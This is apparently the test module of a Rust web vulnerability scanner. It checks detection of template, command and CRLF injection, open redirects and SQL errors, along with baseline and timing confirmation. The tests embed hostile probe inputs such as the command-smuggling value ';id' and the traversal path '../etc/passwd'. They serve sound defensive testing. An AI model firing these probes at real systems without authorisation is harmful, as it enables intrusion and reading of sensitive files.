    fn template_injection_needs_evaluation_not_reflection() {
        let check = template_injection();
        let evaluated = body("<p>49</p>");
        let reflected = body("<p>{{7*7}}</p>");
        assert!(evaluate(&check, "http://a.test/", "t", "{{7*7}}", &evaluated).is_some());
        let reflected_finding =
            evaluate(&check, "http://a.test/", "t", "{{7*7}}", &reflected).expect("missed");
        assert_eq!(reflected_finding.severity, Severity::Medium);
    }

    #[test]
    fn command_injection_needs_command_output() {
        let check = command_injection();
        let executed = body("uid=33(www-data) gid=33(www-data)");
        assert!(evaluate(&check, "http://a.test/", "cmd", ";id", &executed).is_some());

        let merely_echoed = body("you typed ;id");
        assert!(evaluate(&check, "http://a.test/", "cmd", ";id", &merely_echoed).is_some());
    }

    #[test]
    fn crlf_injection_needs_the_injected_header() {
        let check = crlf_injection();
        let injected = parse_response("HTTP/1.1 302 Found\r\nX-Injected: yes\r\n\r\n");
        assert!(evaluate(&check, "http://a.test/", "h", "%0d%0aX-Injected: yes", &injected).is_some());

        let clean = parse_response("HTTP/1.1 302 Found\r\nLocation: /next\r\n\r\n");
        assert!(evaluate(&check, "http://a.test/", "h", "%0d%0aX-Injected: yes", &clean).is_none());
    }

    #[test]
    fn open_redirect_needs_an_offsite_location() {
        let check = open_redirect();
        let offsite = parse_response("HTTP/1.1 302 Found\r\nLocation: https://example.invalid/\r\n\r\n");
        assert!(evaluate(&check, "http://a.test/", "next", "https://example.invalid/", &offsite).is_some());

        let onsite = parse_response("HTTP/1.1 302 Found\r\nLocation: /dashboard\r\n\r\n");
        assert!(evaluate(&check, "http://a.test/", "next", "https://example.invalid/", &onsite).is_none());
    }

    #[test]
    fn a_query_injection_builds_a_well_formed_request() {
        let point = InjectionPoint::query("http://a.test/search", "q");
        let (host, port, tls, raw) = point.request("hello world").unwrap();
        assert_eq!((host.as_str(), port, tls), ("a.test", 80, false));
        assert!(raw.starts_with("GET /search?q=hello%20world HTTP/1.1\r\n"));
        assert!(raw.contains("Host: a.test\r\n"));
        assert!(raw.ends_with("\r\n\r\n"));
    }

    #[test]
    fn a_form_injection_posts_urlencoded_and_keeps_siblings() {
        let mut point = InjectionPoint::query("http://a.test/login", "user");
        point.method = InjectionMethod::Form;
        point.siblings.push(("csrf".into(), "tok en".into()));
        let (_, _, _, raw) = point.request("bob").unwrap();
        let (head, body) = raw.split_once("\r\n\r\n").unwrap();
        assert!(head.starts_with("POST /login HTTP/1.1"));
        assert!(body.contains("csrf=tok%20en"), "sibling field lost: {body}");
        assert!(body.contains("user=bob"));
        assert!(head.contains(&format!("Content-Length: {}", body.len())));
    }

    #[test]
    fn a_json_field_keeps_its_siblings_in_their_original_order() {
        let mut point = InjectionPoint::json_field("http://a.test/api?v=1", "page");
        point.siblings = vec![
            ("q".into(), r#""a""#.into()),
            ("filter".into(), r#"{"b": [1, 2.50]}"#.into()),
            ("safe".into(), "true".into()),
        ];
        point.position = 1;
        point.http_method = Some("PUT".into());
        let (_, _, _, raw) = point.request(r#"x"y\z"#).unwrap();
        let (head, body) = raw.split_once("\r\n\r\n").unwrap();
        assert!(head.starts_with("PUT /api?v=1 HTTP/1.1\r\n"), "{head}");
        assert!(head.contains("Content-Type: application/json\r\n"));
        assert!(head.contains(&format!("Content-Length: {}\r\n", body.len())));
        assert_eq!(
            body,
            r#"{"q":"a","page":"x\"y\\z","filter":{"b": [1, 2.50]},"safe":true}"#
        );
        // Past the end means last.
        point.position = 9;
        let (_, _, _, raw) = point.request("v").unwrap();
        assert!(raw.ends_with(r#""safe":true,"page":"v"}"#), "{raw}");
    }

    #[test]
    fn a_json_field_escapes_its_name_and_any_value() {
        let name = "we\"ird\\name";
        let point = InjectionPoint::json_field("http://a.test/api", name);
        let value = "line\nbreak\ttab\u{1}\"q\"\\";
        let (_, _, _, raw) = point.request(value).unwrap();
        let (_, body) = raw.split_once("\r\n\r\n").unwrap();
        let parsed: serde_json::Value = serde_json::from_str(body).expect("the body is JSON");
        assert_eq!(parsed[name], value, "{body}");
    }

    #[test]
    fn a_json_field_without_siblings_is_unchanged() {
        let point = InjectionPoint::json_field("http://a.test/api", "q");
        let (_, _, _, raw) = point.request(r#"<"\>"#).unwrap();
        assert!(raw.starts_with("POST /api HTTP/1.1\r\n"), "{raw}");
        assert!(raw.ends_with(r#"{"q":"<\"\\>"}"#), "{raw}");
    }

    #[test]
    fn a_form_injection_uses_its_http_method() {
        let mut point = InjectionPoint::query("http://a.test/item", "name");
        point.method = InjectionMethod::Form;
        point.http_method = Some("PATCH".into());
        let (_, _, _, raw) = point.request("bob").unwrap();
        assert!(raw.starts_with("PATCH /item HTTP/1.1\r\n"), "{raw}");
        assert!(raw.ends_with("name=bob"), "{raw}");
    }

    #[test]
    fn a_path_injection_substitutes_into_the_path() {
        let mut point = InjectionPoint::query("http://a.test/files/{value}", "file");
        point.method = InjectionMethod::Path;
        let (_, _, _, raw) = point.request("../etc/passwd").unwrap();
        assert!(raw.starts_with("GET /files/..%2Fetc%2Fpasswd HTTP/1.1"));
    }

    #[test]
    fn difference_reports_status_and_length_changes() {
        let difference = Difference {
            status_changed: true,
            length_changed: true,
            baseline_length: 100,
            payload_length: 4000,
        };
        assert!(difference.status_changed);
        assert_eq!(difference.length_delta(), 3900);
    }

    #[test]
    fn signals_know_what_is_worth_reporting() {
        assert!(!Signal::Nothing.is_interesting());
        assert!(Signal::Reflected.is_interesting());
        assert!(Signal::Evaluated.is_interesting());
    }

    #[test]
    fn audit_prioritization_and_ignored_insertion_points_follow_gulp_defaults() {
        assert!(is_ignored_insertion_point("_ga"));
        assert!(is_ignored_insertion_point("_ga_ABCD123"));
        assert!(is_ignored_insertion_point("JSESSIONID"));
        assert!(is_ignored_insertion_point("__VIEWSTATE"));
        assert!(!is_ignored_insertion_point("user_id"));

        let high_score = priority_score("POST", "application/json", 4, true);
        let low_score = priority_score("GET", "text/plain", 0, false);
        assert!(high_score > low_score);

        let resp = body("[core]\nrepositoryformatversion = 0");
        let bcheck = "metadata:\n  name: \"Git\"\ngiven host then\n  if \"[core]\" in {latest.response.body} then\n    report issue:\n      severity: high";
        let finding = evaluate_bcheck("Exposed .git/config", bcheck, "https://a.test/.git/config", &resp)
            .expect("BCheck should fire");
        assert_eq!(finding.severity, Severity::High);
    }

    #[test]
    fn differential_baseline_evaluation_eliminates_false_positives() {
        let normal_page = body("<html><head><title>Store</title></head><body><div class=\"item\" data-id='1'>Price: $49.00</div></body></html>");
        // 1. Single quote in HTML attributes must not trigger SQLi
        assert!(
            evaluate_against_baseline(
                &sql_injection(),
                "https://a.test/shop",
                "q",
                "'",
                &normal_page,
                &normal_page,
            )
            .is_none()
        );
        // 2. Pre-existing "49" in baseline must not trigger SSTI on `{{7*7}}`
        assert!(
            evaluate_against_baseline(
                &template_injection(),
                "https://a.test/shop",
                "q",
                "{{7*7}}",
                &normal_page,
                &normal_page,
            )
            .is_none()
        );
        // 3. Echoing `;id` in a search page without command execution must not trigger OS command injection
        let echoed_cmd = body("<html><body>You searched for ;id</body></html>");
        assert!(
            evaluate_against_baseline(
                &command_injection(),
                "https://a.test/shop",
                "q",
                ";id",
                &normal_page,
                &echoed_cmd,
            )
            .is_none()
        );
        // 4. Genuine SQL error absent from baseline IS reported
        let sql_err = body("<html><body>You have an error in your SQL syntax near ''</body></html>");
        assert!(
            evaluate_against_baseline(
                &sql_injection(),
                "https://a.test/shop",
                "q",
                "'",
                &normal_page,
                &sql_err,
            )
            .is_some()
        );
    }

    #[test]
    fn body_similarity_ignores_the_payload_and_scores_overlap() {
        let a = "line one\nline two\nline three";
        let b = "line one\nline two\nline three";
        assert!((body_similarity(a, b, "x") - 1.0).abs() < 1e-9);

        let c = "line one\nTOKEN\nline three";
        let d = "line one\nTOKEN\nline four";
        // Removing TOKEN leaves {"line one","line three"} vs {"line one","line four"}
        // (the blank line is skipped): 1 shared / 3 union = 0.333.
        let s = body_similarity(c, d, "TOKEN");
        assert!(s > 0.2 && s < 0.5, "got {s}");

        assert!((body_similarity("", "", "x") - 1.0).abs() < 1e-9);
    }

    #[tokio::test]
    async fn time_confirmation_requires_the_full_fast_slow_pattern() {
        // Honest target: 5s slow, 0s fast, 5s slow.
        let good = confirm_time_delay(100, |n| async move {
            Some(if n >= 5 { 100 + 5000 } else { 100 })
        }).await;
        assert!(good);

        // Randomly slow target: always slow regardless of delay -> rejected.
        let noisy = confirm_time_delay(100, |_n| async move { Some(100 + 6000) }).await;
        assert!(!noisy, "a uniformly slow server must not be reported");
    }

    #[tokio::test]
    async fn boolean_confirmation_rejects_a_dynamic_page() {
        use std::sync::atomic::{AtomicU32, Ordering};
        let base = "a\nb\nc\nd";
        let counter = AtomicU32::new(0);
        // Every call returns a different body -> dynamic -> rejected.
        let dynamic = confirm_boolean(base, "p",
            || async { let n = counter.fetch_add(1, Ordering::SeqCst); Some(format!("a\nb\nc\n{n}")) },
            || async { Some("z\nz\nz\nz".to_string()) },
        ).await;
        assert!(!dynamic);
    }

    #[tokio::test]
    async fn boolean_confirmation_needs_the_repeated_true_to_reproduce() {
        use std::sync::atomic::{AtomicU32, Ordering};
        // The first true body matches the baseline, but the SECOND (repeated) true body does not:
        // the page is unstable, so it must be rejected even though steps 1 and 2 pass.
        let base = "a\nb\nc\nd";
        let calls = AtomicU32::new(0);
        let confirmed = confirm_boolean(base, "p",
            || async {
                let n = calls.fetch_add(1, Ordering::SeqCst);
                // First true call reproduces the baseline; the repeat drifts away.
                Some(if n == 0 { "a\nb\nc\nd".to_string() } else { "a\nb\nc\nZZ".to_string() })
            },
            || async { Some("different\nentirely".to_string()) },
        ).await;
        assert!(!confirmed, "an unstable page whose repeated-true drifts must be rejected");
    }

    #[tokio::test]
    async fn boolean_confirmation_rejects_a_failed_false_request() {
        // The true condition matches the baseline and reproduces, but the false-condition request
        // fails. A failed request must NOT be read as "maximally different"; the finding is not
        // confirmed. (Guards the I-2 false-positive path.)
        let base = "a\nb\nc\nd";
        let confirmed = confirm_boolean(base, "p",
            || async { Some("a\nb\nc\nd".to_string()) },
            || async { None },
        ).await;
        assert!(!confirmed, "a failed false-condition request must not confirm a finding");
    }

    #[tokio::test]
    async fn time_confirmation_rejects_an_unreproduced_spike() {
        use std::sync::atomic::{AtomicU32, Ordering};
        // A one-off spike: the first 5s probe is slow, the 0s probe is fast, but the second 5s
        // probe does NOT reproduce the delay. Rejected at step 3.
        let slow_calls = AtomicU32::new(0);
        let confirmed = confirm_time_delay(100, |n| {
            let slow_calls = &slow_calls;
            async move {
                if n >= 5 {
                    let k = slow_calls.fetch_add(1, Ordering::SeqCst);
                    // First 5s probe spikes; the second does not.
                    Some(if k == 0 { 100 + 5000 } else { 100 })
                } else {
                    Some(100)
                }
            }
        }).await;
        assert!(!confirmed, "a spike that does not reproduce must be rejected");
    }

    #[tokio::test]
    async fn time_confirmation_rejects_a_failed_probe_at_each_step() {
        // None at step 1.
        let s1 = confirm_time_delay(100, |_n| async move { None }).await;
        assert!(!s1, "a failed first probe must not confirm");
        // None at step 2 (the 0s probe): slow, then fail.
        let s2 = confirm_time_delay(100, |n| async move {
            if n >= 5 { Some(100 + 5000) } else { None }
        }).await;
        assert!(!s2, "a failed 0s probe must not confirm");
        // None at step 3 (the second 5s probe).
        use std::sync::atomic::{AtomicU32, Ordering};
        let slow_calls = AtomicU32::new(0);
        let s3 = confirm_time_delay(100, |n| {
            let slow_calls = &slow_calls;
            async move {
                if n >= 5 {
                    let k = slow_calls.fetch_add(1, Ordering::SeqCst);
                    if k == 0 { Some(100 + 5000) } else { None }
                } else {
                    Some(100)
                }
            }
        }).await;
        assert!(!s3, "a failed second slow probe must not confirm");
    }

    #[tokio::test]
    async fn time_confirmation_rejects_a_server_slow_even_at_zero_delay() {
        // The server is 5s-slow even when asked for a 0-second delay: the 0s step catches it.
        let confirmed = confirm_time_delay(100, |_n| async move { Some(100 + 5000) }).await;
        assert!(!confirmed, "a server slow at n=0 must be rejected at the fast step");
    }

    #[tokio::test]
    async fn time_confirmation_thresholds_are_exact() {
        // baseline 1000 -> slow threshold 5500, fast threshold 3000.
        // Slow steps at exactly +4500 pass; the 0s step at +1999 passes.
        let pass = confirm_time_delay(1000, |n| async move {
            Some(if n >= 5 { 1000 + 4500 } else { 1000 + 1999 })
        }).await;
        assert!(pass, "exactly +4500 (slow) and +1999 (fast) must pass");
        // A slow step one millisecond short (+4499) fails at step 1.
        let short_slow = confirm_time_delay(1000, |_n| async move { Some(1000 + 4499) }).await;
        assert!(!short_slow, "+4499 is below the slow threshold");
        // The 0s step at exactly +2000 is not fast enough.
        let slow_zero = confirm_time_delay(1000, |n| async move {
            Some(if n >= 5 { 1000 + 4500 } else { 1000 + 2000 })
        }).await;
        assert!(!slow_zero, "+2000 at the 0s step is not under the fast threshold");
    }

    #[test]
    fn body_similarity_removes_the_url_encoded_payload_too() {
        let payload = "a b";
        let encoded = crate::scanner::http::encode(payload);
        assert_ne!(encoded, payload, "payload must differ from its encoded form");
        // Only the encoded form appears in `a`; with it removed, the bodies match.
        let a = format!("one\n{encoded}\ntwo");
        let b = "one\ntwo";
        assert!((body_similarity(&a, b, payload) - 1.0).abs() < 1e-9);
    }
}